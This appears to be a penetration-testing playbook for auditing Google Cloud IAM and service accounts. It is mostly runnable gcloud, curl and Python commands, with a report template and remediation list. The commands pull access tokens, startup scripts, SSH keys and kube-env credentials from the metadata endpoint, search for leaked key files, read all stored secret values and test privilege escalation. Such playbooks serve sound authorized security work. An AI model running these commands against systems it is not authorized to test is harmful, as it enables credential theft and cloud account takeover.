# GCP IAM & Service Account Audit — Privilege Assessment & Metadata Exploitation

## Overview
Comprehensive playbook for auditing Google Cloud Platform IAM configuration and service
account security. Covers service account enumeration, default service account key leakage
detection, metadata endpoint exploitation for credential extraction, IAM binding analysis
for over-privileged roles, and detection of privilege escalation paths. GCP's default
service accounts and broad predefined roles create significant attack surface when not
properly restricted.

## Prerequisites
```bash
apt-get update && apt-get install -y curl jq
pip install google-auth google-api-python-client
# Install gcloud CLI
curl -sSL https://sdk.cloud.google.com | bash
mkdir -p /workspace/output
export PROJECT_ID="target-project-123"
export TARGET_INSTANCE="10.10.10.90"
```

---

## Phase 1: Service Account Enumeration

```bash
# List all service accounts in the project
gcloud iam service-accounts list --project=$PROJECT_ID \
  --format="table(email,displayName,disabled)" \
  | tee /workspace/output/${PROJECT_ID}_gcp_service_accounts.txt

# Get detailed info for each service account
gcloud iam service-accounts list --project=$PROJECT_ID \
  --format="value(email)" | while read sa; do
    echo "=== $sa ==="
    gcloud iam service-accounts describe "$sa" --format=json 2>/dev/null
    echo ""
  done | tee /workspace/output/${PROJECT_ID}_gcp_sa_details.txt

# List service account keys (external keys indicate potential leakage)
gcloud iam service-accounts list --project=$PROJECT_ID \
  --format="value(email)" | while read sa; do
    KEYS=$(gcloud iam service-accounts keys list --iam-account="$sa" \
      --format="table(keyId,keyType,validAfterTime,validBeforeTime)" 2>/dev/null)
    USER_KEYS=$(echo "$KEYS" | grep -c "USER_MANAGED" 2>/dev/null)
    [ "$USER_KEYS" -gt 0 ] 2>/dev/null && echo "WARNING: $sa has $USER_KEYS user-managed keys"
    echo "=== $sa ==="
    echo "$KEYS"
  done | tee /workspace/output/${PROJECT_ID}_gcp_sa_keys.txt

# Check for default compute engine service account
gcloud iam service-accounts list --project=$PROJECT_ID \
  | grep "compute@developer.gserviceaccount.com"

# Check for default App Engine service account
gcloud iam service-accounts list --project=$PROJECT_ID \
  | grep "@appspot.gserviceaccount.com"

# Find service accounts used by running instances
gcloud compute instances list --project=$PROJECT_ID \
  --format="table(name,zone,serviceAccounts[].email)" 2>/dev/null \
  | tee /workspace/output/${PROJECT_ID}_gcp_instance_sas.txt
```

---

## Phase 2: Default Service Account Key Leakage Detection

```bash
# Check for SA keys in common locations
find /tmp /var/tmp /home -name "*.json" -exec grep -l "private_key" {} \; 2>/dev/null \
  | tee /workspace/output/${PROJECT_ID}_gcp_leaked_keys_local.txt

# Check environment variables for credentials
env | grep -iE "GOOGLE_APPLICATION_CREDENTIALS|GOOGLE_CLOUD_PROJECT|GCLOUD" \
  | tee /workspace/output/${PROJECT_ID}_gcp_env_creds.txt

# Check for exposed keys in source code repositories
for pattern in "private_key_id" "client_email.*gserviceaccount" "type.*service_account"; do
  grep -r "$pattern" /workspace/ --include="*.json" 2>/dev/null
done | tee /workspace/output/${PROJECT_ID}_gcp_key_in_source.txt

# Check Docker images for embedded keys
docker images --format "{{.Repository}}:{{.Tag}}" 2>/dev/null | while read img; do
  docker history "$img" --no-trunc 2>/dev/null | grep -i "GOOGLE\|gcloud\|service.account"
done

# Check well-known credential file locations
GCLOUD_CREDS=(
  "$HOME/.config/gcloud/application_default_credentials.json"
  "$HOME/.config/gcloud/credentials.db"
  "$HOME/.config/gcloud/access_tokens.db"
  "/root/.config/gcloud/application_default_credentials.json"
)

for cred_file in "${GCLOUD_CREDS[@]}"; do
  if [ -f "$cred_file" ]; then
    echo "FOUND: $cred_file"
    head -5 "$cred_file"
  fi
done | tee /workspace/output/${PROJECT_ID}_gcp_local_creds.txt

# Validate discovered key files
for key_file in $(cat /workspace/output/${PROJECT_ID}_gcp_leaked_keys_local.txt 2>/dev/null); do
  SA_EMAIL=$(jq -r '.client_email' "$key_file" 2>/dev/null)
  if [ -n "$SA_EMAIL" ] && [ "$SA_EMAIL" != "null" ]; then
    echo "Valid SA key: $key_file -> $SA_EMAIL"
    gcloud auth activate-service-account --key-file="$key_file" 2>&1 | head -3
  fi
done | tee /workspace/output/${PROJECT_ID}_gcp_validated_keys.txt
```

---

## Phase 3: Metadata Endpoint Exploitation

```bash
# GCP metadata endpoint (from within a GCP instance)
METADATA_URL="http://metadata.google.internal/computeMetadata/v1"
HEADER="Metadata-Flavor: Google"

# Check metadata accessibility
curl -s -H "$HEADER" "$METADATA_URL/" \
  | tee /workspace/output/${PROJECT_ID}_gcp_metadata_root.txt

# Extract project information
curl -s -H "$HEADER" "$METADATA_URL/project/project-id"
echo ""
curl -s -H "$HEADER" "$METADATA_URL/project/numeric-project-id"

# Extract instance metadata
for path in \
  "instance/hostname" \
  "instance/name" \
  "instance/zone" \
  "instance/machine-type" \
  "instance/tags" \
  "instance/description" \
  "instance/network-interfaces/" \
  "instance/service-accounts/" \
  "instance/attributes/"; do
    echo "=== $path ==="
    curl -s -H "$HEADER" "$METADATA_URL/$path" 2>/dev/null
    echo ""
done | tee /workspace/output/${PROJECT_ID}_gcp_instance_metadata.txt

# Extract service account token (most critical)
SA_EMAIL=$(curl -s -H "$HEADER" "$METADATA_URL/instance/service-accounts/default/email")
echo "Service Account: $SA_EMAIL"

TOKEN=$(curl -s -H "$HEADER" \
  "$METADATA_URL/instance/service-accounts/default/token" | jq -r '.access_token')
echo "Access Token: ${TOKEN:0:30}..."
echo "$TOKEN" > /workspace/output/${PROJECT_ID}_gcp_sa_token.txt

# Token scopes
curl -s -H "$HEADER" "$METADATA_URL/instance/service-accounts/default/scopes" \
  | tee /workspace/output/${PROJECT_ID}_gcp_token_scopes.txt

# Extract custom metadata (may contain secrets)
curl -s -H "$HEADER" "$METADATA_URL/instance/attributes/?recursive=true" \
  | python3 -m json.tool | tee /workspace/output/${PROJECT_ID}_gcp_custom_metadata.txt

# Startup script (often contains secrets)
curl -s -H "$HEADER" "$METADATA_URL/instance/attributes/startup-script" \
  | tee /workspace/output/${PROJECT_ID}_gcp_startup_script.txt

# Check for SSH keys in metadata
curl -s -H "$HEADER" "$METADATA_URL/project/attributes/ssh-keys" \
  | tee /workspace/output/${PROJECT_ID}_gcp_ssh_keys.txt

# Kube-env (for GKE nodes — contains kubelet credentials)
curl -s -H "$HEADER" "$METADATA_URL/instance/attributes/kube-env" \
  | tee /workspace/output/${PROJECT_ID}_gcp_kube_env.txt
```

---

## Phase 4: IAM Binding Analysis

```bash
# Get project-level IAM policy
gcloud projects get-iam-policy $PROJECT_ID --format=json \
  | python3 -m json.tool | tee /workspace/output/${PROJECT_ID}_gcp_iam_policy.txt

# List all role bindings
gcloud projects get-iam-policy $PROJECT_ID \
  --format="table(bindings.role,bindings.members)" \
  | tee /workspace/output/${PROJECT_ID}_gcp_role_bindings.txt

# Find overly permissive bindings
gcloud projects get-iam-policy $PROJECT_ID --format=json | python3 -c "
import json, sys
policy = json.load(sys.stdin)
dangerous_roles = [
    'roles/owner', 'roles/editor', 'roles/iam.securityAdmin',
    'roles/iam.serviceAccountAdmin', 'roles/iam.serviceAccountKeyAdmin',
    'roles/iam.serviceAccountTokenCreator', 'roles/iam.serviceAccountUser',
    'roles/compute.admin', 'roles/storage.admin', 'roles/cloudsql.admin',
    'roles/container.admin', 'roles/cloudfunctions.admin'
]
for binding in policy.get('bindings', []):
    role = binding['role']
    members = binding['members']
    if role in dangerous_roles:
        for m in members:
            print(f'DANGEROUS: {m} -> {role}')
    if 'allUsers' in members or 'allAuthenticatedUsers' in members:
        print(f'PUBLIC ACCESS: {role} granted to {[m for m in members if \"all\" in m]}')
" | tee /workspace/output/${PROJECT_ID}_gcp_dangerous_bindings.txt

# Check organization-level policies
gcloud organizations list --format="value(name)" 2>/dev/null | while read org; do
  gcloud organizations get-iam-policy "$org" --format=json 2>/dev/null
done | tee /workspace/output/${PROJECT_ID}_gcp_org_policy.txt

# Folder-level policies
gcloud resource-manager folders list --organization=$(gcloud organizations list --format="value(name)" 2>/dev/null | head -1) \
  --format="value(name)" 2>/dev/null | while read folder; do
    gcloud resource-manager folders get-iam-policy "$folder" --format=json 2>/dev/null
  done

# List custom roles (may have excessive permissions)
gcloud iam roles list --project=$PROJECT_ID --format="table(name,title)" \
  | tee /workspace/output/${PROJECT_ID}_gcp_custom_roles.txt

# Inspect custom role permissions
gcloud iam roles list --project=$PROJECT_ID --format="value(name)" | while read role; do
  echo "=== $role ==="
  gcloud iam roles describe "$role" --project=$PROJECT_ID \
    --format="value(includedPermissions)" 2>/dev/null
done | tee /workspace/output/${PROJECT_ID}_gcp_custom_role_perms.txt
```

---

## Phase 5: Over-Privileged Role Detection

```bash
# Analyze service account permissions for over-privilege
gcloud iam service-accounts list --project=$PROJECT_ID \
  --format="value(email)" | while read sa; do
    echo "=== $sa ==="
    # Get all roles assigned to this SA
    gcloud projects get-iam-policy $PROJECT_ID --format=json \
      | jq -r ".bindings[] | select(.members[] | contains(\"$sa\")) | .role"
  done | tee /workspace/output/${PROJECT_ID}_gcp_sa_roles.txt

# Check for Editor/Owner on default service accounts
gcloud projects get-iam-policy $PROJECT_ID --format=json | python3 -c "
import json, sys
policy = json.load(sys.stdin)
for binding in policy.get('bindings', []):
    for member in binding['members']:
        if 'compute@developer.gserviceaccount.com' in member or \
           '@appspot.gserviceaccount.com' in member:
            if binding['role'] in ['roles/editor', 'roles/owner']:
                print(f'DEFAULT SA WITH {binding[\"role\"]}: {member}')
" | tee /workspace/output/${PROJECT_ID}_gcp_default_sa_risk.txt

# Detect primitive roles in use (overly broad)
gcloud projects get-iam-policy $PROJECT_ID --format=json \
  | jq -r '.bindings[] | select(.role | startswith("roles/editor") or startswith("roles/owner") or startswith("roles/viewer")) | "\(.role): \(.members | join(", "))"' \
  | tee /workspace/output/${PROJECT_ID}_gcp_primitive_roles.txt

# Use Policy Analyzer to find effective permissions
gcloud asset analyze-iam-policy --project=$PROJECT_ID \
  --identity="serviceAccount:default@${PROJECT_ID}.iam.gserviceaccount.com" \
  --format=json 2>/dev/null | tee /workspace/output/${PROJECT_ID}_gcp_effective_perms.txt

# Check for SA impersonation permissions
gcloud projects get-iam-policy $PROJECT_ID --format=json | python3 -c "
import json, sys
policy = json.load(sys.stdin)
impersonation_roles = [
    'roles/iam.serviceAccountTokenCreator',
    'roles/iam.serviceAccountUser'
]
for binding in policy.get('bindings', []):
    if binding['role'] in impersonation_roles:
        print(f\"IMPERSONATION: {binding['role']} -> {binding['members']}\")
" | tee /workspace/output/${PROJECT_ID}_gcp_impersonation.txt

# Cross-project access check
gcloud projects list --format="value(projectId)" 2>/dev/null | while read proj; do
  gcloud projects get-iam-policy "$proj" --format=json 2>/dev/null \
    | jq -r ".bindings[].members[]" | grep "$PROJECT_ID"
done | sort -u | tee /workspace/output/${PROJECT_ID}_gcp_cross_project.txt
```

---

## Phase 6: Privilege Escalation Path Assessment

```bash
# Test if stolen token can create new SA keys
gcloud iam service-accounts keys create /tmp/test-key.json \
  --iam-account="default@${PROJECT_ID}.iam.gserviceaccount.com" 2>&1 \
  | tee /workspace/output/${PROJECT_ID}_gcp_key_create_test.txt
rm -f /tmp/test-key.json

# Test if token can set IAM policy
gcloud projects get-iam-policy $PROJECT_ID --format=json > /tmp/current-policy.json 2>/dev/null
echo "Policy retrieval: $?"

# Test if token can create new service accounts
gcloud iam service-accounts create pentest-sa --display-name="Pentest SA" \
  --project=$PROJECT_ID 2>&1 | head -3

# Test access to critical services
echo "=== Storage Buckets ==="
gsutil ls -p $PROJECT_ID 2>/dev/null | head -10 \
  | tee /workspace/output/${PROJECT_ID}_gcp_buckets.txt

echo "=== Compute Instances ==="
gcloud compute instances list --project=$PROJECT_ID --format="table(name,zone,status)" 2>/dev/null \
  | tee /workspace/output/${PROJECT_ID}_gcp_instances.txt

echo "=== Cloud SQL ==="
gcloud sql instances list --project=$PROJECT_ID 2>/dev/null \
  | tee /workspace/output/${PROJECT_ID}_gcp_sql.txt

echo "=== Cloud Functions ==="
gcloud functions list --project=$PROJECT_ID 2>/dev/null \
  | tee /workspace/output/${PROJECT_ID}_gcp_functions.txt

echo "=== Secrets Manager ==="
gcloud secrets list --project=$PROJECT_ID 2>/dev/null \
  | tee /workspace/output/${PROJECT_ID}_gcp_secrets.txt

# Try to read secrets
gcloud secrets list --project=$PROJECT_ID --format="value(name)" 2>/dev/null | while read secret; do
  echo "=== $secret ==="
  gcloud secrets versions access latest --secret="$secret" 2>/dev/null
done | tee /workspace/output/${PROJECT_ID}_gcp_secret_values.txt

# Check for Cloud Function code download (may contain hardcoded secrets)
gcloud functions list --project=$PROJECT_ID --format="value(name)" 2>/dev/null | while read func; do
  gcloud functions describe "$func" --project=$PROJECT_ID --format=json 2>/dev/null \
    | jq -r '.sourceArchiveUrl // .sourceUploadUrl // empty'
done | tee /workspace/output/${PROJECT_ID}_gcp_function_sources.txt

# Test container registry access
gcloud container images list --project=$PROJECT_ID 2>/dev/null \
  | tee /workspace/output/${PROJECT_ID}_gcp_container_images.txt
```

---

## Report Template

```
# GCP IAM & Service Account Audit Report — [PROJECT_ID]
Date: [DATE]
Tester: [NAME]

## Executive Summary
[Assessment of GCP IAM security posture]

## Findings

### 1. Service Accounts
- Total SAs: [count]
- Default SAs in use: [YES/NO]
- SAs with user-managed keys: [count]
- Disabled SAs: [count]

### 2. Key Management
- Leaked keys found: [count]
- Keys in source code: [count]
- Keys in environment: [count]

### 3. Metadata Service
- Accessible: [YES/NO]
- Startup script secrets: [YES/NO]
- SSH keys in metadata: [YES/NO]
- Kube-env exposed: [YES/NO]

### 4. IAM Bindings
- Owner/Editor bindings: [count]
- Public access (allUsers): [YES/NO]
- Service account impersonation: [list]
- Dangerous bindings: [count]

### 5. Privilege Escalation
- Key creation: [possible/blocked]
- SA creation: [possible/blocked]
- IAM modification: [possible/blocked]
- Accessible services: [list]

## Risk Rating: [CRITICAL/HIGH/MEDIUM/LOW]

## Recommendations
1. Remove default service accounts from all workloads
2. Use Workload Identity instead of SA keys
3. Apply least-privilege predefined roles (avoid Editor/Owner)
4. Enable Organization Policy constraints for SA key creation
5. Rotate and audit all user-managed SA keys
6. Remove secrets from metadata and startup scripts
7. Use Secret Manager for all sensitive configuration
8. Enable VPC Service Controls to limit API access scope
```

---

## Pro Tips

1. **Default compute SA with Editor role** is the most common GCP misconfiguration — full project access
2. **Metadata endpoint** requires `Metadata-Flavor: Google` header — most SSRF filters don't add custom headers
3. **kube-env** metadata on GKE nodes contains bootstrap credentials for kubelet — cluster compromise
4. **SA key files** are JSON with embedded private keys — they never expire unless explicitly deleted
5. **serviceAccountTokenCreator** role enables SA impersonation — as dangerous as having the SA key itself
6. **Startup scripts** in metadata frequently contain hardcoded database credentials and API keys

## Summary

GCP IAM audit flow: enumerate all service accounts → check for user-managed keys (leakage risk) → scan for leaked keys in filesystem/env/source → access metadata endpoint for token/secrets → extract startup script → analyze IAM bindings for over-privileged roles → identify default SAs with Editor/Owner → check SA impersonation permissions → test privilege escalation (key creation, SA creation) → enumerate accessible resources (buckets, SQL, secrets, functions) → document blast radius.
